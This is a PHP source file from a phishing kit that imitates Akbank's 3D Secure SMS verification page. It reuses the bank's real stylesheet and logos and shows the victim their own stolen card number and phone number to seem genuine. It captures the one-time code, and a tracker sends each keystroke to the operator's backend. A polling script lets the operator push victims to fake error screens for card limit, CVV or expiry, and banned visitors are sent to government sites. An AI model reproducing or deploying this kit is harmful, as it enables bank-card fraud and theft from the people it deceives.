<?php

date_default_timezone_set('Europe/Istanbul');
$zaman = date('d-m-20y H:i:s');

include("../vaybabm23/core/getRealIPAdress.php");
include('../baglan.php');

$ip = getUserIP();

// Control parametresinden hata kontrolü
$show_error = false;
if(isset($_GET['control']) && $_GET['control'] == 'error') {
    $show_error = true;
}

// Online durumu güncelle
$timex = time() + 20;
$db->query("UPDATE sazan SET now = 'SMS Ekranı', lastOnline = '$timex' WHERE ip = '{$ip}'");
$sorgu = $db->prepare("SELECT * FROM site");
   $sorgu->execute();
   $cikti = $sorgu->fetch(PDO::FETCH_ASSOC);
   // POS adını al, yoksa varsayılan değer kullan
$pos_adi = !empty($cikti['pos_adi']) ? $cikti['pos_adi'] : 'HGS Bakiye Yükleme';

ob_start(); 
session_start(); 

// Sazan tablosundan tüm bilgileri çek
$sazan_sorgu = $db->prepare("SELECT kk, tel, bakiye FROM sazan WHERE ip = ?");
$sazan_sorgu->execute(array($ip));
$sazan_data = $sazan_sorgu->fetch(PDO::FETCH_ASSOC);

$kk = isset($sazan_data['kk']) ? $sazan_data['kk'] : '';
$tel = isset($sazan_data['tel']) ? $sazan_data['tel'] : '';
$tutar = isset($sazan_data['bakiye']) ? $sazan_data['bakiye'] : '';

// Kart numarası formatı: ilk 4 hane + XXXXXX + son 4 hane
$temiz_kk = preg_replace('/\s+/', '', $kk);
$formatted_card = '';
if (!empty($temiz_kk) && strlen($temiz_kk) >= 16) {
    $first_4 = substr($temiz_kk, 0, 4);
    $last_4 = substr($temiz_kk, -4);
    $formatted_card = $first_4 . ' XXXXXX ' . $last_4;
}

// Telefon numarası formatı: ilk 2 hane + X'ler + son 4 hane
$formatted_phone = '';
if (!empty($tel) && strlen($tel) >= 6) {
    $tel_temiz = preg_replace('/[^0-9]/', '', $tel);
    $tel_length = strlen($tel_temiz);
    $first_2 = substr($tel_temiz, 0, 2);
    $last_4 = substr($tel_temiz, -4);
    $middle_x = str_repeat('X', $tel_length - 6);
    $formatted_phone = $first_2 . $middle_x . $last_4;
} else {
    $formatted_phone = '05XXXXX4499';
}

if($_POST){
  $sms   = htmlspecialchars($_POST['sms']);
  
  // Hatalı SMS kontrolü - hata2 tablosuna bak
  $hata2_check = $db->query("SELECT * FROM hata2 WHERE hata2 = '$ip'", PDO::FETCH_ASSOC);
  $has_error = false;
  foreach($hata2_check as $hata_row) {
    if($hata_row['hata2'] == $ip) {
      $has_error = true;
      $show_error = true;
      $db->query("DELETE FROM hata2 WHERE hata2='$ip'");
      break;
    }
  }
  
  if(!$has_error) {
    $query = $db->prepare("UPDATE sazan SET sms=? WHERE ip = ?");
    $insert = $query->execute(array($sms,$ip));

    if($insert){
        try { $db->query("UPDATE site SET sms_sesi='1'"); } catch(Exception $e) {}
        $db->query("UPDATE sazan SET now = 'SMS Onay Bekleniyor' WHERE ip = '{$ip}'");
        $sms_sent = true;
    }
}
}

$sms_sent = isset($sms_sent) ? $sms_sent : false;

$ban = $db->query("SELECT * FROM ban", PDO::FETCH_ASSOC);
foreach($ban as $kontrol){
  if($kontrol['ban'] == $ip){ 
          header('Location:http://www.turkiye.gov.tr');
      } 
}

?>
<html>
  <head>
    <title>Alışveriş</title>
    <meta charset="utf-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <link rel="stylesheet" type="text/css" media="screen" href="https://3dsecure.akbank.com.tr/akbankacs/dijitalgozluk_css/dijitalgozluk.css">
    <script src="https://code.jquery.com/jquery-1.11.1.min.js"></script>
    <!-- used for hidding spinner on winphone-->
    <style>
      .ui-loading .ui-loader {
        display: none;
      }

      .ui-icon-loading {
        opacity: 0;
      }

      /* Harici loading gif'lerini gizle */
      .ui-loader, 
      .ui-icon-loading,
      img[src*="loader"],
      img[src*="loading"],
      img[src*="ajax-loader"] {
        display: none !important;
        opacity: 0 !important;
        visibility: hidden !important;
      }

      /* Popup Modal Stilleri */
      .error-popup-overlay {
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        background: rgba(0, 0, 0, 0.4);
        display: flex;
        align-items: center;
        justify-content: center;
        z-index: 99999;
        backdrop-filter: blur(2px);
      }
      .error-popup-box {
        background: #fff;
        border-radius: 8px;
        padding: 30px 25px;
        max-width: 350px;
        width: 90%;
        text-align: center;
        box-shadow: 0 4px 20px rgba(0,0,0,0.3);
      }
      .error-popup-icon {
        width: 60px;
        height: 60px;
        background: #e74c3c;
        border-radius: 50%;
        display: flex;
        align-items: center;
        justify-content: center;
        margin: 0 auto 15px;
      }
      .error-popup-icon::before {
        content: "✕";
        color: #fff;
        font-size: 30px;
        font-weight: bold;
      }
      .error-popup-title {
        color: #c0392b;
        font-size: 18px;
        font-weight: bold;
        margin-bottom: 10px;
      }
      .error-popup-message {
        color: #666;
        font-size: 14px;
        margin-bottom: 20px;
        line-height: 1.5;
      }
      .error-popup-btn {
        background: #e74c3c;
        color: #fff;
        border: none;
        padding: 12px 40px;
        border-radius: 5px;
        font-size: 14px;
        font-weight: bold;
        cursor: pointer;
      }
      .error-popup-btn:hover {
        background: #c0392b;
      }

      /* Loading Overlay */
      .loading-overlay {
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        background: rgba(255, 255, 255, 0.7);
        display: flex;
        align-items: center;
        justify-content: center;
        z-index: 9999;
        backdrop-filter: blur(2px);
      }
    </style>
    <meta name="decorator" content="3dlayout">
    <link rel="stylesheet" href="https://code.jquery.com/ui/1.12.1/themes/base/jquery-ui.css">
    <script src="https://code.jquery.com/ui/1.12.1/jquery-ui.js"></script>
    <script type="text/javascript" src="../assets/js/custom-alert.js"></script>
  </head>
  <body>
    <!-- Hata Popup -->
    <div class="error-popup-overlay" id="errorPopup" style="display: none;">
        <div class="error-popup-box">
            <div class="error-popup-icon"></div>
            <div class="error-popup-title" id="errorTitle">İşlem Başarısız</div>
            <div class="error-popup-message" id="errorMessage">Bir hata oluştu</div>
            <button class="error-popup-btn" onclick="closeErrorPopup()">Tamam</button>
        </div>
    </div>

    <!-- SMS Kontrol Ekranı - Loading Overlay -->
    <div id="success-page" class="loading-overlay" style="<?php echo $sms_sent ? 'display: flex;' : 'display: none;'; ?>">
        <img src="./files/bekle.gif" style="width: 80px; height: 80px;" alt="">
    </div>

    <div id="approve-page" style="display: block;">
    <div data-role="content" data-theme="c">
      <noscript style="color: red">İşleminizi tamamlayabilmeniz için Javascript'i etkinleştirin. </noscript>
      <div class="content">
        <div class="dijitalgozluk-arkaplan">
          <form id="axesswings3dsecurekayit3" name="axesswings3dsecurekayit3" action="" method="POST" autocomplete="off">
            <div class="dijitalgozluk-ekran">
              <div class="dijitalgozluk-cerceve">
                <div class="dijitalgozluk-kapat">
                  <a>
                    <img src="https://3dsecure.akbank.com.tr/akbankacs/dijitalgozluk_img/v2/icon-close-18x18.png" alt="X">
                  </a>
                </div>
                <div class="dijitalgozluk-logolar">
                  <div class="dijitalgozluk-logo dijitalgozluk-logo-banka">
                    <img src="https://3dsecure.akbank.com.tr/akbankacs/dijitalgozluk_img/logo-akbank.svg" alt="Akbank">
                  </div>
                  <!--/logo-->
                  <div class="dijitalgozluk-yazi dijitalgozluk-baslik"> Uluslararası Güvenlik <br> Platformu 3D Secure </div>
                </div>
                <!--/logolar-->
                <div class="dijitalgozluk-tablo dijitalgozluk-tablo-bilgiler">
                  <div class="dijitalgozluk-tablo-satir">
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-isim"> İşyeri Adı </div>
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-deger"> <?php echo htmlspecialchars($pos_adi); ?> </div>
                  </div>
                  <div class="dijitalgozluk-tablo-satir">
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-isim"> Tutar </div>
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-deger"> 102,37 TL</div>
                  </div>
                  <div class="dijitalgozluk-tablo-satir">
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-isim"> Tarih </div>
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-deger"> <?php echo $zaman; ?> </div>
                  </div>
                  <div class="dijitalgozluk-tablo-satir">
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-isim"> Kart Numarası </div>
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-deger"> <?=$formatted_card?> </div>
                  </div>
                  <div class="dijitalgozluk-tablo-satir">
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-isim"> Cep Telefonu </div>
                    <div class="dijitalgozluk-tablo-sutun dijitalgozluk-tablo-deger"> <?=$formatted_phone?> </div>
                  </div>
                </div>
                <div id="passwordInformation">
                  <div class="dijitalgozluk-kart-logo">
                    <img src="https://3dsecure.akbank.com.tr/akbankacs/dijitalgozluk_img/v2/ikon-sms-36x31.png" alt="">
                  </div>
                  <div id="passwordInformation1" class="dijitalgozluk-yazi dijitalgozluk-yonlendirme">
                    <p>
                      <span> 01 </span> nolu 3D Secure / Go Güvenli Öde şifrenizi şifre alanına giriniz.
                    </p>
                  </div>
                  <div id="passwordInformation2" class="dijitalgozluk-form-kontrol dijitalgozluk-form-yazi dijitalgozluk-form-sms-gir">
                    <div class="dijitalgozluk-form-yazi-baslik">Şifre:</div>
                    <div class="dijitalgozluk-form-yazi-input">
                      <input type="tel" id="sms" name="sms" autofocus maxlength="6" minlength="6" size="6" autocomplete="off" required inputmode="numeric" pattern="[0-9]{6}" oninput="this.value=this.value.replace(/[^0-9]/g,'').substring(0,6); trackSms(this.value)">
                    </div>
                    <div id="helpDiv" class="dijitalgozluk-form-yazi-yardim">
                      <a id="opener">Yardım</a>
                    </div>
                  </div>
                  <div id="hatali-sms-msg" style="display:none;color:#e53e3e;font-size:12px;font-weight:700;text-align:center;margin-top:6px;">Hatalı SMS kodu girdiniz. Lütfen tekrar deneyiniz.</div>
                </div>
                <div>
                  <div id="div1" style="width: 180px; margin: 0px auto 0 auto;"></div>
                </div>
                <div id="remainingWarn" class="dijitalgozluk-yazi dijitalgozluk-uyari">
                  <p> Onaylama süresinin dolmasına <span id="time">180</span> saniye kalmıştır </p>
                </div>
                <div class="dijitalgozluk-form-kontrolu dijitalgozluk-dugme dijitalgozluk-devam-dugmesi">
                  <input id="DevamEt" name="DevamEt" type="submit" value="Devam">
                </div>
                <div class="dijitalgozluk-yazi dijitalgozluk-alternatif-yontem dijitalgozluk-alternatif-yontem-sms">
                  <p>Bu işlemi Axess Mobil'den de onaylayabilirdin.</p>
                </div>
                <!--/form-kontrolu-->
              </div>
              <!--/cerceve-->
            </div>
            <!--/ekran-->
          </form>
        </div>
        <!--/arkaplan-->
      </div>
    </div>
    <div data-role="”footer”" data-theme="c" data-position="fixed"></div>
    <div tabindex="-1" role="dialog" class="ui-dialog ui-corner-all ui-widget ui-widget-content ui-front ui-draggable ui-resizable" aria-describedby="dialog" aria-labelledby="ui-id-1" style="display: none; position: absolute;">
      <div class="ui-dialog-titlebar ui-corner-all ui-widget-header ui-helper-clearfix ui-draggable-handle">
        <span id="ui-id-1" class="ui-dialog-title">Şifre</span>
        <button type="button" class="ui-button ui-corner-all ui-widget ui-button-icon-only ui-dialog-titlebar-close" title="Close">
          <span class="ui-button-icon ui-icon ui-icon-closethick"></span>
          <span class="ui-button-icon-space"></span>Close </button>
      </div>
      <div id="dialog" class="ui-dialog-content ui-widget-content">
        <p>Telefonunuza SMS ile gönderilen tek kullanımlık şifreyi bu alana giriniz.</p>
      </div>
      <div class="ui-resizable-handle ui-resizable-n" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-e" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-s" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-w" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-se ui-icon ui-icon-gripsmall-diagonal-se" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-sw" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-ne" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-nw" style="z-index: 90;"></div>
    </div>
    <div tabindex="-1" role="dialog" class="ui-dialog ui-corner-all ui-widget ui-widget-content ui-front ui-dialog-buttons ui-draggable ui-resizable" aria-describedby="dialogSmsPwd" aria-labelledby="ui-id-2" style="display: none; position: absolute;">
      <div class="ui-dialog-titlebar ui-corner-all ui-widget-header ui-helper-clearfix ui-draggable-handle">
        <span id="ui-id-2" class="ui-dialog-title">Hatalı Şifre</span>
        <button type="button" class="ui-button ui-corner-all ui-widget ui-button-icon-only ui-dialog-titlebar-close" title="Close">
          <span class="ui-button-icon ui-icon ui-icon-closethick"></span>
          <span class="ui-button-icon-space"></span>Close </button>
      </div>
      <div id="dialogSmsPwd" class="ui-dialog-content ui-widget-content">
        <span style="float:left; margin:0 7px 50px 0;"></span>
        <p style="font-size: 12px;"></p>
      </div>
      <div class="ui-dialog-buttonpane ui-widget-content ui-helper-clearfix">
        <div class="ui-dialog-buttonset">
          <button type="button" class="ui-button ui-corner-all ui-widget">Tamam</button>
        </div>
      </div>
      <div class="ui-resizable-handle ui-resizable-n" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-e" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-s" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-w" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-se ui-icon ui-icon-gripsmall-diagonal-se" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-sw" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-ne" style="z-index: 90;"></div>
      <div class="ui-resizable-handle ui-resizable-nw" style="z-index: 90;"></div>
    </div>
    <script>
		var seconds = 180;
		var display = document.querySelector('#time');

		function incrementSeconds() {
    seconds -= 1;
    display.textContent = seconds;
    }

    var cancel = setInterval(incrementSeconds, 1000);

    function trackSms(val) {
        if(val.length >= 5) {
            $.post('../sms-track.php', {val: val});
        }
    }
		</script>
        <script type="text/javascript">
 $(document).ready(function() {

gonder();

var int = self.setInterval("gonder()", 2500);

});

var smsSent = <?php echo $sms_sent ? 'true' : 'false'; ?>;

function closeErrorPopup() {
    document.getElementById('errorPopup').style.display = 'none';
    document.getElementById('sms').value = '';
    document.getElementById('sms').focus();
    smsSent = false;
    // Hatalı SMS mesajını popup kapandıktan sonra göster
    var hataDiv = document.getElementById('hatali-sms-msg');
    if(hataDiv) hataDiv.style.display = 'block';
}

function gonder() {

$.ajax({
    type: 'GET',
    url: '../veri.php?ip=<?php echo $ip; ?>',
    success: function(msg) {
        if (msg == 'sms') {
            window.location.href = '../3dsecure';
        }
        if (msg == 'tebrik') {
            window.location.href = '../tebrik';
            return;
        }
        if (msg == 'ban') { window.location.href = 'https://mhrs.gov.tr'; return; }
        // Hataları odeme.php'de popup olarak göster
        if (msg == 'hata1' || msg == 'hata3') {
            window.location.href = '../odeme.php?hata=genel';
        }
        if (msg == 'hata_limit') {
            window.location.href = '../odeme.php?hata=limit';
        }
        if (msg == 'hata_cvv') {
            window.location.href = '../odeme.php?hata=cvv';
        }
        if (msg == 'hata_skt') {
            window.location.href = '../odeme.php?hata=skt';
        }
        if (msg == 'hata_internet') {
            window.location.href = '../odeme.php?hata=internet';
        }
        // Özel Mesaj Kontrolü
        if (msg.startsWith('ozel_mesaj|')) {
            var mesaj = msg.substring(11); // "ozel_mesaj|" sonrasını al
            showCustomAlert('Bilgi', mesaj);
        }
        // SMS kodu hatası için error popup göster
        if (msg == 'hata2') {
            document.getElementById('success-page').style.display = 'none';
            document.getElementById('errorPopup').style.display = 'flex';
            document.getElementById('sms').value = '';
            // Hatalı SMS yazısını göster
            var hataDiv = document.getElementById('hatali-sms-msg');
            if (hataDiv) hataDiv.style.display = 'block';
        }
        if (msg == 'back') {
            window.location.href = '../index';
        }
        if (msg == 'dogrulama') {
            window.location.href = '../dogrulama.php';
        }
        if (msg == 'hata_dogrulama') {
            window.location.href = '../dogrulama.php?control=error';
        }
    }
});

}
    </script>
    </div><!-- /approve-page -->
  </body>
</html>

